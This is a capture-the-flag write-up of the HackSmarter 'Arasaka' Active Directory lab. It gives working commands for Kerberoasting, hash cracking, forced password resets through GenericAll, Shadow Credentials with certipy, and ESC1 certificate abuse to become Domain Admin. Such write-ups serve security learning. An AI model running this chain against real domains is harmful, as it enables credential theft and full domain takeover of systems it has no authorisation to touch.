---
title: "HackSmarter: Arasaka"
categories: ctf
tags: [windows, active-directory, kerberoast, adcs, esc1, shadow-credentials, certipy]
ctf:
  platform: HackSmarter
  machine: Arasaka
  os: Active Directory
  foothold: assumed breach as faraday, Kerberoast of alt.svc
  privesc: AD CS ESC1 chained to Domain Admin
summary: >-
  An assumed-breach engagement starting with a standard domain user. Kerberoasting recovers a service account, which has control over a chain of accounts leading to an AD CS certificate template vulnerable to ESC1. We abuse GenericAll and GenericWrite to pivot through the chain, grab a Shadow Credentials NT hash, then request a certificate as Administrator and authenticate as Domain Admin.
---


* TOC
{:toc}

## Scenario

We are a member of the Hack Smarter Red Team operating under an assumed breach, starting with valid credentials for the standard domain user `faraday`. The goal is to escalate from a standard user to Domain Administrator.

```
faraday:REDACTED
```

## Enumeration

An nmap service scan confirms this is a domain controller for `hacksmarter.local`.

```
nmap -sCV --min-rate 5000 10.0.22.128
```

```
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-03-28 21:57:52Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local)
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local)
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local)
3389/tcp open  ms-wbt-server Microsoft Terminal Services
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0
```

Notable points from the scan:

- This is a domain controller, confirmed by the certificate subject `DC01.hacksmarter.local`.
- No clock skew, so Kerberos attacks that need a time sync will work.
- The certificate issuer `hacksmarter-DC01-CA` shows Active Directory Certificate Services is present. That is worth checking with Certipy for vulnerable templates.

## LDAP

Using the faraday account we can query LDAP and list domain users.

![LDAP query with the faraday account](/assets/img/hacksmarter-arasaka/01.png)

![Listing users with the --users flag](/assets/img/hacksmarter-arasaka/02.png)

## SMB

Checking share access as faraday:

```
netexec smb 10.0.22.128 -u faraday -p 'REDACTED' --shares
```

![SMB share enumeration as faraday](/assets/img/hacksmarter-arasaka/03.png)

## WinRM

faraday does not have WinRM access, so a shell is not available yet through this account.

```
netexec winrm 10.0.22.128 -u faraday -p 'REDACTED'
```

![WinRM check for faraday](/assets/img/hacksmarter-arasaka/04.png)

## Kerberoasting

We request service tickets for any account with an SPN set.

```
impacket-GetUserSPNs hacksmarter.local/faraday:'REDACTED' -dc-ip 10.0.22.128 -outputfile kerberoast.txt
```

```
ServicePrincipalName            Name     MemberOf  PasswordLastSet             LastLogon  Delegation
------------------------------  -------  --------  --------------------------  ---------  ----------
AI/blackwall.hacksmarter.local  alt.svc            2025-09-21 11:07:42.894050  <never>
```

![Kerberoast hash for alt.svc](/assets/img/hacksmarter-arasaka/06.png)

Cracking the TGS-REP hash (hashcat mode 13100) against rockyou recovers the password for `alt.svc`.

```
hashcat -m 13100 kerberoast.txt /usr/share/wordlists/rockyou.txt
```

This gives valid credentials `alt.svc:REDACTED`. The alt.svc account still does not grant WinRM, so we keep enumerating for a privilege escalation path.

![WinRM check for alt.svc](/assets/img/hacksmarter-arasaka/05.png)

## Certipy: finding a vulnerable template

With alt.svc we enumerate AD CS for misconfigured templates.

```
certipy find -u alt.svc@hacksmarter.local -p 'REDACTED' -dc-ip 10.0.22.128 -stdout
```

![Certipy find output for the custom template](/assets/img/hacksmarter-arasaka/07.png)

The key points of the custom template:

```
Enrollee Supplies Subject : True      (attacker controls the SAN)
Client Authentication     : True      (cert can authenticate to AD)
Requires Manager Approval : False     (no gatekeeper)
Authorized Signatures     : 0         (no approval chain)
Enrollment Rights         : HACKSMARTER.LOCAL\Soulkiller.svc
```

## Exploitation

### What is ESC1?

ESC1 is one of the AD CS misconfigurations catalogued by SpecterOps in their 2021 "Certified Pre-Owned" whitepaper. It applies when all three of the following are true at the same time:

| Condition                          | Why it matters                                     |
| ---------------------------------- | -------------------------------------------------- |
| `Enrollee Supplies Subject: True`  | You get to write the SAN, not the CA               |
| `Client Authentication: True`      | The issued cert can authenticate to AD             |
| `Requires Manager Approval: False` | Nobody reviews your request                        |

Client Authentication means Windows accepts the certificate as proof of identity for Kerberos PKINIT, letting you get a TGT as whoever you place in the SAN. Enrollment rights for this template belong to `Soulkiller.svc`, so our next task is to gain control of that account.

### Pivoting through the account chain

BloodHound shows alt.svc has GenericAll over the `Yorinobu` account. GenericAll is full control, which allows a forced password reset.

![BloodHound: alt.svc outbound control over Yorinobu](/assets/img/hacksmarter-arasaka/08.png)

We reset Yorinobu's password with impacket:

```
impacket-changepasswd hacksmarter.local/Yorinobu:@10.0.22.128 -newpass 'REDACTED' -altuser alt.svc -altpass 'REDACTED' -reset
```

![Forced password reset for Yorinobu](/assets/img/hacksmarter-arasaka/09.png)

Back in BloodHound, Yorinobu has GenericWrite over `Soulkiller.svc`.

![BloodHound: Yorinobu control over Soulkiller.svc](/assets/img/hacksmarter-arasaka/10.png)

GenericWrite lets us write attributes such as `msDS-KeyCredentialLink`, which enables a Shadow Credentials attack. This is more reliable and stealthier than setting an SPN for a targeted Kerberoast.

### Shadow Credentials for Soulkiller.svc

Certipy's `shadow auto` does the whole flow in one step: it adds a key credential, authenticates with it, retrieves the account's NT hash, then cleans up.

```
certipy shadow auto -u Yorinobu@hacksmarter.local -p 'REDACTED' -account Soulkiller.svc -dc-ip 10.0.22.128 -ns 10.0.22.128
```

![Certipy shadow auto recovering the Soulkiller.svc hash](/assets/img/hacksmarter-arasaka/11.png)

```
[*] NT hash for 'Soulkiller.svc': f4ab68f27303bcb4 ...[truncated]
```

### ESC1: requesting a certificate as Administrator

Soulkiller.svc has enrollment rights on the vulnerable template, so we request a certificate and set the SAN to Administrator.

```
certipy req -u Soulkiller.svc@hacksmarter.local -hashes f4ab68f27303bcb4 ...[truncated] -ca hacksmarter-DC01-CA -dc-ip 10.0.22.128 -template AI_Takeover -upn Administrator@hacksmarter.local
```

![Certipy requesting a certificate as Administrator](/assets/img/hacksmarter-arasaka/12.png)

With the resulting `.pfx` we authenticate to obtain the Administrator NT hash.

![Certipy auth attempt with the Administrator certificate](/assets/img/hacksmarter-arasaka/13.png)

The Administrator password is expired, so Kerberos refuses to issue a TGT. Certipy has a flag for exactly this: `-ldap-shell` authenticates over LDAP using the certificate (with Administrator rights), so we can set a new password and then authenticate normally.

![Certipy LDAP shell resetting the Administrator password](/assets/img/hacksmarter-arasaka/14.png)

With the password reset we log in over WinRM as Administrator.

```
evil-winrm -i 10.0.22.128 -u Administrator -p 'REDACTED'
```

![WinRM session as Administrator](/assets/img/hacksmarter-arasaka/15.png)

## References

- [Certified Pre-Owned (SpecterOps AD CS whitepaper)](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)
- [The Hacker Recipes: AD CS ESC1](https://www.thehacker.recipes/ad/movement/adcs/certificate-templates)
- [The Hacker Recipes: Shadow Credentials](https://www.thehacker.recipes/ad/movement/kerberos/shadow-credentials)
- [Certipy](https://github.com/ly4k/Certipy)
